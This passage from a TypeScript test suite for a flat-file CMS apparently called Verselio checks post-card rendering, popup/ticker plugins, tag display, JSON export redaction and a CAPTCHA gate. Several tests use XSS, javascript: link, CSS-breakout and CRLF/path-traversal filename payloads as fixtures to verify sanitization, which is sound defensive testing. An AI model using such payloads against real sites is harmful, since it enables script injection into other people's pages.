    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();
    const targetPost = state.posts.find((p) => p.status === 'published' && !p.paywall.enabled)!;
    assert.ok(targetPost, 'Seeded non-paywalled published post must exist');

    // Default (showFullContent = false): renders excerpt, not full-content block
    const defaultBuild = await buildStaticSiteZip(state);
    assert.ok(defaultBuild.files['index.html'].includes('vsl-card-excerpt'));
    assert.ok(!defaultBuild.files['index.html'].includes('vsl-card-full-content'));

    // Enable showFullContent on active theme
    const activeTheme = state.themes.find((t) => t.id === state.cmsSettings.activeThemeId) || state.themes[0];
    activeTheme.postCardDesign = {
      ...normalizePostCardDesign(activeTheme.postCardDesign),
      showFullContent: true,
    };

    const fullBuild = await buildStaticSiteZip(state);
    const indexHtml = fullBuild.files['index.html'];
    assert.ok(indexHtml.includes('vsl-card-full-content'), 'Full content container must render when showFullContent is true');
    assert.ok(!indexHtml.includes('vsl-card-excerpt'), 'Truncated excerpt must be replaced by full content');
    assert.ok(fullBuild.files['assets/style.css'].includes('.vsl-card-full-content'), 'Stylesheet must include full-content card styles');
    const firstBlockText = targetPost.blocks.find((b) => b.data.text)?.data.text?.slice(0, 24) || '';
    if (firstBlockText) {
      assert.ok(indexHtml.includes(firstBlockText), 'Whole post block text must appear inside card');
    }
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Magnific Popup, Top to the Page, and Ticker plugins export cleanly and sanitize malicious XSS payloads', async () => {
  const {
    POPUP_PLUGIN_ID,
    TOP_TO_PAGE_PLUGIN_ID,
    TICKER_PLUGIN_ID,
    POPUP_ANIMATION_OPTIONS,
    createDefaultPopupItem,
  } = await import('../src/utils/sitePlugins');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-site-plugins-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();

    // Verify all 3 built-in plugins are automatically registered
    const popupPlg = state.plugins.find((p) => p.id === POPUP_PLUGIN_ID);
    const topPlg = state.plugins.find((p) => p.id === TOP_TO_PAGE_PLUGIN_ID);
    const tickerPlg = state.plugins.find((p) => p.id === TICKER_PLUGIN_ID);
    assert.ok(popupPlg && topPlg && tickerPlg, 'All 3 new plugins must be registered in built-in plugins');
    assert.equal(POPUP_ANIMATION_OPTIONS.length, 10, 'Popup plugin must provide all 10 animation options');

    const samplePost = state.posts.find((p) => p.status === 'published')!;
    const samplePage = state.pages.find((p) => p.status === 'published' && p.slug !== 'index' && !p.is404)!;
    const sampleMedia = state.media[0];

    // Configure multi-selected popups covering all features + XSS PoC
    popupPlg.enabled = true;
    popupPlg.config = {
      popups: [
        createDefaultPopupItem({
          id: 'pop-home-1',
          name: 'Homepage Promo',
          selected: true,
          position: 'top',
          alignment: 'right',
          widthPx: 460,
          heightPx: 260,
          contentFormat: 'html',
          content: '<h3>Limited Release</h3><p>Safe text</p><script>alert(1)</script><img src="x" onerror="alert(2)">',
          targetType: 'homepage',
          media: {
            enabled: true,
            url: sampleMedia?.url || '/src/assets/images/hero-arch.jpg',
            kind: 'image',
            alt: 'Edition cover',
            sizeMode: 'custom',
            widthPx: 180,
            heightPx: 120,
            position: 'left',
          },
          displayBehavior: 'until-click',
          buttonText: 'Visit Post',
          linkType: 'post',
          linkTarget: samplePost.slug,
          animation: 'blink',
          blinkFrequencyHz: 3,
          blinkDurationSec: 5,
        }),
        createDefaultPopupItem({
          id: 'pop-home-2',
          name: 'Homepage Timed Notice',
          selected: true,
          position: 'bottom',
          alignment: 'left',
          widthPx: 380,
          heightPx: 180,
          contentFormat: 'markdown',
          content: '**Timed Banner** with [evil](javascript:alert(9)) and [store](store.html)',
          targetType: 'homepage',
          displayBehavior: 'auto-duration',
          durationSec: 6,
          animation: 'flip-horizontal',
        }),
        createDefaultPopupItem({
          id: 'pop-post-only',
          name: 'Specific Post Popup',
          selected: true,
          position: 'center',
          alignment: 'center',
          contentFormat: 'text',
          content: 'Line 1\nLine 2 <script>bad()</script>',
          targetType: 'post',
          targetSlug: samplePost.slug,
          displayBehavior: 'until-click',
          buttonText: '', // must default to "Cancel"
          linkType: 'none',
          animation: 'fade-slide',
        }),
        createDefaultPopupItem({
          id: 'pop-page-only',
          name: 'Specific Page Popup',
          selected: true,
          targetType: 'page',
          targetSlug: samplePage.slug,
          animation: 'slide-bottom',
        }),
        createDefaultPopupItem({
          id: 'pop-unselected',
          name: 'Unselected Hidden Popup',
          selected: false,
          targetType: 'all',
        }),
      ],
    };

    // Configure Top to the Page plugin with a picture
    topPlg.enabled = true;
    topPlg.config = {
      imageUrl: sampleMedia?.url || '/src/assets/images/hero-arch.jpg',
      sizePx: 60,
      position: 'bottom-left',
      shape: 'rounded',
      bottomThresholdPx: 180,
    };

    // Configure Ticker plugin with text, valid link, and XSS javascript: link
    tickerPlg.enabled = true;
    tickerPlg.config = {
      label: 'WIRE',
      position: 'top',
      fontFamily: "Georgia, 'Times New Roman', serif",
      fontSizePx: 16,
      bannerHeightPx: 44,
      speedPxPerSec: 95,
      backgroundColor: '#111827',
      textColor: '#f9fafb',
      accentColor: '#e11d48',
      pauseOnHover: true,
      items: [
        { id: 't1', text: 'Breaking Issue #42', linkUrl: 'store.html', openInNewTab: false },
        { id: 't2', text: 'Blocked Malicious Link', linkUrl: 'javascript:alert(1)', openInNewTab: true },
        { id: 't3', text: 'Plain News Flash', linkUrl: '', openInNewTab: false },
      ],
    };

    const build = await buildStaticSiteZip(state);
    const indexHtml = build.files['index.html'];
    const postHtml = build.files[`posts/${samplePost.slug}.html`];
    const pageHtml = build.files[`${samplePage.slug}.html`];
    const css = build.files['assets/style.css'];
    const fx = build.files['assets/site-fx.js'];

    // 1. Multi-select popups on Homepage (pop-home-1 + pop-home-2 both present; post-only, page-only, unselected absent)
    assert.ok(indexHtml.includes('data-popup-id="pop-home-1"'), 'First selected homepage popup must render');
    assert.ok(indexHtml.includes('data-popup-id="pop-home-2"'), 'Second selected homepage popup must also render simultaneously');
    assert.ok(!indexHtml.includes('data-popup-id="pop-post-only"'), 'Post-specific popup must not appear on homepage');
    assert.ok(!indexHtml.includes('data-popup-id="pop-unselected"'), 'Unselected popup must never appear');
    assert.ok(indexHtml.includes('vsl-pos-top vsl-align-right'), 'Popup top/right positioning must be applied');
    assert.ok(indexHtml.includes('vsl-pos-bottom vsl-align-left'), 'Popup bottom/left positioning must be applied');
    assert.ok(indexHtml.includes('width:460px;min-height:260px'), 'Custom pixel dimensions must be applied');
    assert.ok(indexHtml.includes('mfp-anim-blink') && indexHtml.includes('--mfp-blink-period:0.333s') && indexHtml.includes('--mfp-blink-count:15'), 'Blink frequency & duration CSS vars must be emitted');
    assert.ok(indexHtml.includes('mfp-anim-flip-horizontal'), 'Flip-horizontal animation class must be emitted');
    assert.ok(indexHtml.includes('vsl-media-left') && indexHtml.includes('width:180px;height:120px'), 'Optional popup media position and custom dimensions must render');
    assert.ok(indexHtml.includes(`href="posts/${samplePost.slug}.html"`) && indexHtml.includes('Visit Post'), 'Popup redirect link to CMS post must resolve');
    assert.ok(indexHtml.includes('data-mfp-behavior="auto-duration" data-mfp-duration="6"'), 'Auto-duration timed popup must emit duration attributes');

    // Popup XSS sanitization checks
    assert.ok(!indexHtml.includes('<script>alert(1)</script>'), 'Popup HTML must strip script tags');
    assert.ok(!indexHtml.includes('onerror="alert(2)"'), 'Popup HTML must strip event handlers');
    assert.ok(!indexHtml.includes('javascript:alert(9)'), 'Popup Markdown must neutralize javascript: links');

    // Specific post & page popup targeting + default "Cancel" button
    assert.ok(postHtml.includes('data-popup-id="pop-post-only"'), 'Post-targeted popup must render on target post');
    assert.ok(postHtml.includes('>Cancel</button>'), 'Empty buttonText must default to Cancel');
    assert.ok(!postHtml.includes('<script>bad()</script>'), 'Plain text popup must HTML-escape script tags');
    assert.ok(pageHtml.includes('data-popup-id="pop-page-only"'), 'Page-targeted popup must render on target page');

    // 2. Top to the Page plugin checks
    assert.ok(indexHtml.includes('data-vsl-top-page="true"') && indexHtml.includes('data-threshold="180"'), 'Top to the Page button must be emitted');
    assert.ok(indexHtml.includes('alt="Back to top"'), 'Configured picture must be rendered inside Top to the Page button');
    assert.ok(css.includes('.vsl-top-page-btn{') && css.includes('left:24px;') && css.includes('width:60px;height:60px;border-radius:12px'), 'Top to the Page CSS must reflect size, corner, and shape');
    assert.ok(fx.includes('window.scrollTo({ top: 0'), 'Top to the Page runtime must scroll back to top');

    // 3. Ticker plugin checks
    assert.ok(indexHtml.includes('data-vsl-ticker="true" data-speed="95"'), 'Ticker banner must render with configured speed');
    assert.ok(indexHtml.includes('WIRE') && indexHtml.includes('Breaking Issue #42') && indexHtml.includes('href="store.html"'), 'Ticker text and safe links must render');
    assert.ok(indexHtml.includes('<span>Plain News Flash</span>'), 'Plain text ticker item must render as span without link');
    assert.ok(indexHtml.includes('<span>Blocked Malicious Link</span>'), 'Rejected ticker URL must degrade to plain text span');
    assert.ok(!indexHtml.includes('javascript:alert(1)'), 'Ticker must block javascript: URLs');
    assert.ok(css.includes('.vsl-ticker-bar{') && css.includes('font-size:16px') && css.includes('height:44px') && css.includes('Georgia'), 'Ticker CSS must apply chosen font, size, and height');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Tag display options work on post cards and at the end of posts and pages with per-entry overrides and XSS escaping', async () => {
  const { normalizePostCardDesign } = await import('../src/utils/postCardDesign');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-tag-options-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();

    const targetPost = state.posts.find((p) => p.status === 'published')!;
    const targetPage = state.pages.find((p) => p.status === 'published' && p.slug !== 'index' && !p.is404)!;
    const activeTheme = state.themes.find((t) => t.id === state.cmsSettings.activeThemeId) || state.themes[0];
    assert.ok(targetPost && targetPage && activeTheme, 'Expected seeded published post, page, and active theme');

    targetPost.tags = ['Architecture', '<script>alert("xss")</script>'];
    targetPage.tags = ['Studio Guide', 'Manifesto'];

    // Case 1: Global defaults ON, Card showTags ON, no per-entry override
    state.siteSettings.showTagsAtPostEnd = true;
    state.siteSettings.showTagsAtPageEnd = true;
    activeTheme.postCardDesign = {
      ...normalizePostCardDesign(activeTheme.postCardDesign),
      showTags: true,
    };
    delete targetPost.showTagsAtEnd;
    delete targetPage.showTagsAtEnd;

    const buildOn = await buildStaticSiteZip(state);
    const indexOn = buildOn.files['index.html'];
    const postOn = buildOn.files[`posts/${targetPost.slug}.html`];
    const pageOn = buildOn.files[`${targetPage.slug}.html`];
    const cssOn = buildOn.files['assets/style.css'];

    assert.ok(cssOn.includes('.vsl-entry-tags') && cssOn.includes('.vsl-card-tags') && cssOn.includes('.vsl-tag-chip'), 'Stylesheet must include tag chip and entry-end tag rules');
    assert.ok(indexOn.includes('class="vsl-card-tags"'), 'Post card must render dedicated tag row when showTags is true');
    assert.ok(indexOn.includes('href="search.html?q=Architecture"') && indexOn.includes('#Architecture'), 'Post card tag chip must link to search.html?q=');
    assert.ok(postOn.includes('class="vsl-entry-tags"') && postOn.includes('href="../search.html?q=Architecture"'), 'Post footer must render clickable tags with ../search.html link');
    assert.ok(pageOn.includes('class="vsl-entry-tags"') && pageOn.includes('href="search.html?q=Studio%20Guide"') && pageOn.includes('#Studio Guide'), 'Page footer must render clickable tags with search.html link');

    // XSS protection: raw script tag must never appear in index or post HTML
    assert.ok(!indexOn.includes('<script>alert("xss")</script>'), 'Post card tags must HTML-escape script tags');
    assert.ok(!postOn.includes('<script>alert("xss")</script>'), 'Post end tags must HTML-escape script tags');
    assert.ok(postOn.includes('&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;'), 'Escaped tag text should be safely rendered');

    // Case 2: Global defaults ON, per-entry override OFF, and Card showTags OFF
    targetPost.showTagsAtEnd = false;
    targetPage.showTagsAtEnd = false;
    activeTheme.postCardDesign = {
      ...normalizePostCardDesign(activeTheme.postCardDesign),
      showTags: false,
    };

    const buildOverrideOff = await buildStaticSiteZip(state);
    assert.ok(!buildOverrideOff.files['index.html'].includes('class="vsl-card-tags"'), 'Post card tags must be hidden when showTags is false');
    assert.ok(!buildOverrideOff.files[`posts/${targetPost.slug}.html`].includes('class="vsl-entry-tags"'), 'Post end tags must be hidden when per-entry showTagsAtEnd is false');
    assert.ok(!buildOverrideOff.files[`${targetPage.slug}.html`].includes('class="vsl-entry-tags"'), 'Page end tags must be hidden when per-entry showTagsAtEnd is false');

    // Case 3: Global defaults OFF, per-entry override ON
    state.siteSettings.showTagsAtPostEnd = false;
    state.siteSettings.showTagsAtPageEnd = false;
    targetPost.showTagsAtEnd = true;
    targetPage.showTagsAtEnd = true;

    const buildOverrideOn = await buildStaticSiteZip(state);
    assert.ok(buildOverrideOn.files[`posts/${targetPost.slug}.html`].includes('class="vsl-entry-tags"'), 'Per-entry showTagsAtEnd: true must override global false on posts');
    assert.ok(buildOverrideOn.files[`${targetPage.slug}.html`].includes('class="vsl-entry-tags"'), 'Per-entry showTagsAtEnd: true must override global false on pages');

    // Case 4: Global defaults OFF, no per-entry override -> both hidden
    delete targetPost.showTagsAtEnd;
    delete targetPage.showTagsAtEnd;
    const buildGlobalOff = await buildStaticSiteZip(state);
    assert.ok(!buildGlobalOff.files[`posts/${targetPost.slug}.html`].includes('class="vsl-entry-tags"'), 'Global showTagsAtPostEnd: false must hide post end tags');
    assert.ok(!buildGlobalOff.files[`${targetPage.slug}.html`].includes('class="vsl-entry-tags"'), 'Global showTagsAtPageEnd: false must hide page end tags');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('JSON Export supports CMS Bundle, Headless API, JSON Feed 1.1, single-entry export, static feed.json, and strict privacy redaction', async () => {
  const {
    serializeJsonExport,
    buildSingleEntryJson,
    sanitizeJsonFilename,
  } = await import('../src/utils/jsonExport');
  const { startVerselioServer } = await import('./verselioServer');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-json-export-'));
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();

    // Inject sensitive fields to verify strict exclusion & redaction
    const post = state.posts.find((p) => p.status === 'published')!;
    post.workflow.notifyWebhookUrl = 'https://hooks.internal.local/secret-token-xyz';
    post.paywall.paypalReceiver = 'private-merchant@verselio.internal';
    post.starVotes = { 'voter-secret-1': 5 };
    post.likeVoters = ['voter-secret-1'];
    if (state.authors[0]) {
      state.authors[0].email = 'author-private@verselio.internal';
    }
    state.orders.push({
      id: 'ord-secret-1',
      createdAt: new Date().toISOString(),
      customerName: 'Secret Buyer',
      customerEmail: 'buyer@private.example',
      shippingAddress: '123 Private Ln',
      items: [],
      discount: 0,
      total: 42,
      currency: 'USD',
      gateway: 'stripe',
      status: 'paid',
    });

    // 1. Portable CMS Bundle (default redacted)
    const bundleRes = serializeJsonExport(state, {
      format: 'cms-bundle',
      collections: ['posts', 'pages', 'authors', 'tags'],
      publishedOnly: true,
      includeRevisions: false,
      redactPrivateData: true,
      pretty: true,
      filename: '../../evil"\r\nX-Injected: 1',
    });
    assert.equal(bundleRes.filename, 'evil-x-injected-1.json', 'Filename sanitization must block traversal and CRLF header injection');
    assert.equal(sanitizeJsonFilename('My Site Export.json'), 'my-site-export.json');

    const parsedBundle = JSON.parse(bundleRes.jsonString);
    assert.equal(parsedBundle.schema, 'verselio.cms.export/v1');
    assert.equal(parsedBundle.redacted, true);
    assert.ok(Array.isArray(parsedBundle.collections.posts) && parsedBundle.collections.posts.length > 0);
    assert.equal(parsedBundle.collections.users, undefined, 'Admin users must never be exported');
    assert.equal(parsedBundle.collections.orders, undefined, 'Customer orders must never be exported');
    assert.equal(parsedBundle.collections.paymentGateways, undefined, 'Payment gateways must never be exported');
    assert.equal(parsedBundle.collections.securitySettings, undefined, 'Security settings must never be exported');
    assert.equal(parsedBundle.collections.backups, undefined, 'Backup vault records must never be exported');
    assert.ok(!bundleRes.jsonString.includes('secret-token-xyz'), 'Webhook secret must be redacted');
    assert.ok(!bundleRes.jsonString.includes('private-merchant@verselio.internal'), 'PayPal receiver must be redacted');
    assert.ok(!bundleRes.jsonString.includes('author-private@verselio.internal'), 'Author email must be redacted');
    assert.ok(!bundleRes.jsonString.includes('voter-secret-1'), 'Voter IDs must not be exposed');
    assert.ok(!bundleRes.jsonString.includes('buyer@private.example'), 'Customer order PII must never appear');

    // 2. Headless API Feed (minified)
    const headlessRes = serializeJsonExport(state, {
      format: 'headless-api',
      collections: ['posts', 'pages'],
      publishedOnly: true,
      pretty: false,
    });
    assert.ok(!headlessRes.jsonString.includes('\n'), 'Minified JSON must contain no newlines');
    const parsedHeadless = JSON.parse(headlessRes.jsonString);
    assert.equal(parsedHeadless.schema, 'verselio.headless.api/v1');
    assert.ok(parsedHeadless.data.posts[0].path.startsWith('/posts/'), 'Headless post must include canonical path');
    assert.ok(typeof parsedHeadless.data.posts[0].readingTimeMinutes === 'number', 'Headless post must include readingTimeMinutes');

    // 3. JSON Feed 1.1 + static site feed.json
    const feedRes = serializeJsonExport(state, { format: 'json-feed' });
    const parsedFeed = JSON.parse(feedRes.jsonString);
    assert.equal(parsedFeed.version, 'https://jsonfeed.org/version/1.1');
    assert.ok(Array.isArray(parsedFeed.items) && parsedFeed.items.length > 0);

    const staticBuild = await buildStaticSiteZip(state);
    assert.ok(staticBuild.files['feed.json'], 'Static site bundle must include feed.json');
    assert.ok(staticBuild.files['index.html'].includes('application/feed+json'), 'Static HTML head must advertise JSON Feed 1.1');
    const staticFeed = JSON.parse(staticBuild.files['feed.json']);
    assert.equal(staticFeed.version, 'https://jsonfeed.org/version/1.1');
    assert.ok(!staticBuild.files['feed.json'].includes('author-private@verselio.internal'), 'Public feed.json must never leak author emails');

    // 4. Single-entry JSON export
    const single = buildSingleEntryJson(post, state);
    const parsedSingle = JSON.parse(single.jsonString);
    assert.equal(parsedSingle.schema, 'verselio.entry.export/v1');
    assert.equal(parsedSingle.entry.id, post.id);
    assert.ok(!single.jsonString.includes('secret-token-xyz'), 'Single-entry JSON must redact private webhooks');

    // 5. Server route auth check (unauthenticated POST /api/export/json must return 401)
    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const unauthRes = await fetch(`${srv.url}/api/export/json`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ format: 'headless-api' }),
    });
    assert.equal(unauthRes.status, 401, 'POST /api/export/json must enforce authentication');
  } finally {
    if (srv) await srv.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('50 Customizable Post Cards catalog, Dice randomizer, single/group CRUD, 3D flip-flop & reference static export, CSS sanitization, and vault persistence', async () => {
  const {
    BUILT_IN_POST_CARD_TEMPLATES,
    createCustomCardTemplate,
    deleteCardTemplates,
    duplicateCardTemplates,
    getInitialPostCardTemplates,
    mutatePostCardDesign,
    randomizePostCardDesign,
    restoreBuiltInCardTemplates,
    updateCardTemplate,
  } = await import('../src/utils/postCardCatalog');
  const { buildPostCardCss } = await import('../src/utils/postCardDesign');

  // 1. Exactly 50 distinct customizable built-in templates
  assert.equal(BUILT_IN_POST_CARD_TEMPLATES.length, 50, 'Catalog must contain exactly 50 built-in Post Cards');
  const uniqueIds = new Set(BUILT_IN_POST_CARD_TEMPLATES.map((t) => t.id));
  const uniqueNames = new Set(BUILT_IN_POST_CARD_TEMPLATES.map((t) => t.name));
  assert.equal(uniqueIds.size, 50, 'All 50 built-in Post Cards must have unique IDs');
  assert.equal(uniqueNames.size, 50, 'All 50 built-in Post Cards must have unique names');

  // Must cover all reference picture archetypes, circular/geometric shapes, sizes, colors & 3D flip-flop animations
  const layouts = new Set(BUILT_IN_POST_CARD_TEMPLATES.map((t) => t.config.layout));
  const shapes = new Set(BUILT_IN_POST_CARD_TEMPLATES.map((t) => t.config.imageShape));
  const animations = new Set(BUILT_IN_POST_CARD_TEMPLATES.map((t) => t.config.animation));
  const sizes = new Set(BUILT_IN_POST_CARD_TEMPLATES.map((t) => t.config.size));

  for (const requiredLayout of [
    'diagonal-split',
    'diagonal-dark',
    'numbered-cover',
    'inset-knockout',
    'material-avatar',
    'teaser-thumb',
    'color-panel',
    'mirror-reflect',
    'circular-showcase',
    'polaroid-print',
    'minimal-editorial',
  ]) {
    assert.ok(layouts.has(requiredLayout as any), `Catalog must include layout "${requiredLayout}"`);
  }
  assert.ok(shapes.has('circle'), 'Catalog must include circular picture shape');
  assert.ok(shapes.has('hexagon') && shapes.has('arch') && shapes.has('diamond'), 'Catalog must include geometric picture shapes');
  assert.ok(animations.has('flip-flop-y') && animations.has('flip-flop-x'), 'Catalog must include 3D flip-flop X and Y animations');
  assert.ok(sizes.size >= 5, 'Catalog must span multiple distinct card sizes');

  // 2. Dice Randomizer & Evolve/Mutate produce valid distinct designs
  let seedVal = 0.13;
  const detRng = () => {
    seedVal = (seedVal * 9301 + 49297) % 233280;
    return seedVal / 233280;
  };
  const rolled1 = randomizePostCardDesign(detRng);
  const rolled2 = randomizePostCardDesign(detRng);
  assert.ok(rolled1.name.length > 0 && rolled1.config.layout);
  assert.ok(rolled2.name.length > 0 && rolled2.config.layout);
  assert.notEqual(
    JSON.stringify(rolled1.config),
    JSON.stringify(rolled2.config),
    'Consecutive Dice rolls must produce distinct card designs'
  );
  const evolved = mutatePostCardDesign(rolled1.config, detRng);
  assert.equal(evolved.useCustomColors, true);
  assert.ok(evolved.bgColor && evolved.accentColor);

  // 3. Single & Group CRUD (create, modify, duplicate, single delete, bulk group delete, restore)
  let list = getInitialPostCardTemplates();
  assert.equal(list.length, 50);

  const createdRes = createCustomCardTemplate(list, {
    name: 'My Custom Flip Card',
    category: 'flip-flop',
    summary: 'Custom double-sided showcase',
    config: { ...rolled1.config, animation: 'flip-flop-y', imageShape: 'circle' },
  });
  list = createdRes.templates;
  assert.equal(list.length, 51);
  assert.equal(createdRes.created.name, 'My Custom Flip Card');

  list = updateCardTemplate(list, createdRes.created.id, {
    name: 'My Updated Flip Card',
    config: { ...createdRes.created.config, animation: 'flip-flop-x' },
  });
  const updated = list.find((t) => t.id === createdRes.created.id);
  assert.equal(updated?.name, 'My Updated Flip Card');
  assert.equal(updated?.config.animation, 'flip-flop-x');

  // Duplicate 2 cards in group
  const dupTargetIds = [list[0].id, list[1].id];
  list = duplicateCardTemplates(list, dupTargetIds);
  assert.equal(list.length, 53);

  // Single delete
  list = deleteCardTemplates(list, [createdRes.created.id]);
  assert.equal(list.length, 52);
  assert.equal(list.some((t) => t.id === createdRes.created.id), false);

  // Group delete 5 built-in cards at once
  const groupToDelete = list.filter((t) => t.builtIn).slice(0, 5).map((t) => t.id);
  list = deleteCardTemplates(list, groupToDelete);
  assert.equal(list.length, 47);

  // Restore missing built-ins brings them back without removing custom duplicates
  list = restoreBuiltInCardTemplates(list);
  assert.equal(list.length, 52);

  // 4. Static HTML5 export + CSS injection sanitization for Flip-Flop, Diagonal, Knockout, Mirror & Circular cards
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-cards50-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();
    assert.equal(state.postCardTemplates?.length, 50, 'Fresh vault must seed all 50 Post Card templates');

    // Persist custom + group-deleted templates across store reload
    const modifiedTemplates = deleteCardTemplates(
      createCustomCardTemplate(state.postCardTemplates || [], {
        name: 'Vault Persisted Card',
        category: 'custom',
        config: rolled1.config,
      }).templates,
      [BUILT_IN_POST_CARD_TEMPLATES[0].id, BUILT_IN_POST_CARD_TEMPLATES[1].id]
    );
    store.updateState((s) => {
      s.postCardTemplates = modifiedTemplates;
    });
    const reloadedStore = new FlatFileCmsStore(tmpDir);
    const reloaded = reloadedStore.getState();
    assert.equal(reloaded.postCardTemplates?.length, 49);
    assert.ok(reloaded.postCardTemplates?.some((t) => t.name === 'Vault Persisted Card'));

    // Security: CSS injection in custom colors must be blocked by sanitizeCssColor
    const activeTheme = reloaded.themes.find((t) => t.id === reloaded.cmsSettings.activeThemeId) || reloaded.themes[0];
    const evilCss = buildPostCardCss({
      ...activeTheme,
      postCardDesign: {
        ...BUILT_IN_POST_CARD_TEMPLATES[7].config, // flip-flop-y
        useCustomColors: true,
        bgColor: 'red; background:url(javascript:alert(1))',
        accentColor: '#10b981; } body { display:none',
      },
    });
    assert.ok(!evilCss.includes('javascript:'), 'Malicious CSS color injection must be sanitized');
    assert.ok(!evilCss.includes('display:none'), 'CSS breakout payload must be sanitized');
    assert.ok(evilCss.includes('.vsl-flip-inner'), 'Flip-flop CSS must emit 3D .vsl-flip-inner rules');

    // Static export with 3D Flip-Flop card
    activeTheme.postCardDesign = {
      ...BUILT_IN_POST_CARD_TEMPLATES.find((t) => t.config.animation === 'flip-flop-y')!.config,
    };
    const flipBuild = await buildStaticSiteZip(reloaded);
    assert.ok(flipBuild.files['index.html'].includes('vsl-flip-card'), 'Exported index.html must render 3D flip-flop card markup');
    assert.ok(flipBuild.files['index.html'].includes('vsl-flip-back'), 'Exported index.html must render flip-flop back face');
    assert.ok(flipBuild.files['assets/site-fx.js'].includes('data-vsl-flip-toggle'), 'site-fx.js must wire click flip toggle');

    // Static export with Inset Knockout + Mirror Reflect + Diagonal Split
    activeTheme.postCardDesign = {
      ...BUILT_IN_POST_CARD_TEMPLATES.find((t) => t.config.layout === 'inset-knockout')!.config,
    };
    const knockoutBuild = await buildStaticSiteZip(reloaded);
    assert.ok(knockoutBuild.files['index.html'].includes('vsl-knockout-panel'), 'Inset knockout layout must render floating panel');

    activeTheme.postCardDesign = {
      ...BUILT_IN_POST_CARD_TEMPLATES.find((t) => t.config.layout === 'mirror-reflect')!.config,
    };
    const mirrorBuild = await buildStaticSiteZip(reloaded);
    assert.ok(mirrorBuild.files['index.html'].includes('vsl-mirror-reflection'), 'Mirror reflect layout must render reflection layer');

    activeTheme.postCardDesign = {
      ...BUILT_IN_POST_CARD_TEMPLATES.find((t) => t.config.layout === 'diagonal-split')!.config,
    };
    const diagBuild = await buildStaticSiteZip(reloaded);
    assert.ok(diagBuild.files['index.html'].includes('vsl-layout-diagonal-split'), 'Diagonal split layout must render diagonal class');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Optional CAPTCHA for Pages & Posts: math/visual-code/slider challenges, XSS & CSP safety, and static HTML5 export', async () => {
  const {
    buildEntryCaptchaGateHtml,
    decodeUtf8Base64,
    encodeUtf8Base64,
    generateMathChallenge,
    generateVisualCodeChallenge,
    normalizeEntryCaptcha,
    verifyCaptchaAnswer,
  } = await import('../src/utils/captcha');

  // Challenge generators & answer verification
  let seq = 0;
  const detRng = (max: number) => (seq++ * 3) % Math.max(1, max);
  const mathEasy = generateMathChallenge('easy', detRng);
  const mathHard = generateMathChallenge('hard', detRng);
  assert.ok(mathEasy.question.includes('+'));
  assert.equal(verifyCaptchaAnswer(mathEasy.answer, mathEasy.answer), true);
  assert.equal(verifyCaptchaAnswer(mathEasy.answer, '99999'), false);
  assert.ok(mathHard.question.includes('×'));

  const vis = generateVisualCodeChallenge('medium', detRng);
  assert.equal(vis.code.length, 5);
  assert.ok(vis.svg.includes('<svg') && vis.svg.includes('<text'));
  assert.equal(verifyCaptchaAnswer(vis.code, vis.code.toLowerCase()), true);

  // UTF-8 Base64 roundtrip
  const unicodeBody = '<p>Protected monograph — Zürich &amp; 東京 🚀</p>';
  assert.equal(decodeUtf8Base64(encodeUtf8Base64(unicodeBody)), unicodeBody);

  // Disabled CAPTCHA passes HTML straight through
  const passthrough = buildEntryCaptchaGateHtml(
    { id: 'p1', type: 'post', slug: 'open', title: 'Open' },
    unicodeBody,
    { enabled: false }
  );
  assert.equal(passthrough, unicodeBody);

  // Enabled CAPTCHA escapes XSS in title/description/button and emits zero inline event handlers
  const normalized = normalizeEntryCaptcha({
    enabled: true,
    mode: 'visual-code',
    difficulty: 'hard',
    title: '<img src=x onerror=alert(1)>Verify',
    description: '<script>alert(2)</script>Solve below',
    buttonLabel: 'Unlock "Now"',
  });
  const gatedHtml = buildEntryCaptchaGateHtml(
    { id: 'p2', type: 'page', slug: 'vault', title: 'Vault' },
    '<p>Top secret page body</p>',
    normalized
  );
  assert.ok(gatedHtml.includes('data-vsl-captcha-gate="true"'));
  assert.ok(gatedHtml.includes('data-captcha-mode="visual-code"'));
  assert.ok(!gatedHtml.includes('<script>alert(2)</script>'), 'XSS in CAPTCHA description must be escaped');
  assert.ok(!gatedHtml.includes('<img src=x'), 'XSS tag in CAPTCHA title must be entity-escaped');
  assert.ok(gatedHtml.includes('&lt;img src=x'), 'Escaped title text should preserve safe literal characters');
  assert.ok(!gatedHtml.includes('Top secret page body'), 'Protected body must not be exposed as plaintext inside HTML');
  const strippedAttrValues = gatedHtml.replace(/"[^"]*"/g, '""');
  assert.ok(!/<[a-z][^>]*\son[a-z]+\s*=/i.test(strippedAttrValues), 'CAPTCHA gate HTML tags must have zero inline on* event handlers');

  // Slider mode markup
  const sliderHtml = buildEntryCaptchaGateHtml(
    { id: 'p3', type: 'post', slug: 'slide', title: 'Slide' },
    '<p>Slider body</p>',
    { enabled: true, mode: 'slider' }
  );
  assert.ok(sliderHtml.includes('data-vsl-captcha-slider-thumb="true"'));
  assert.ok(sliderHtml.includes('role="slider"'));

  // Full static HTML5 export with CAPTCHA enabled on one Post and one Page
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-captcha-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();
    const targetPost = state.posts.find((p) => p.status === 'published')!;
    const targetPage = state.pages.find((p) => p.status === 'published' && p.slug !== 'index' && !p.is404)!;
    targetPost.captcha = {
      enabled: true,
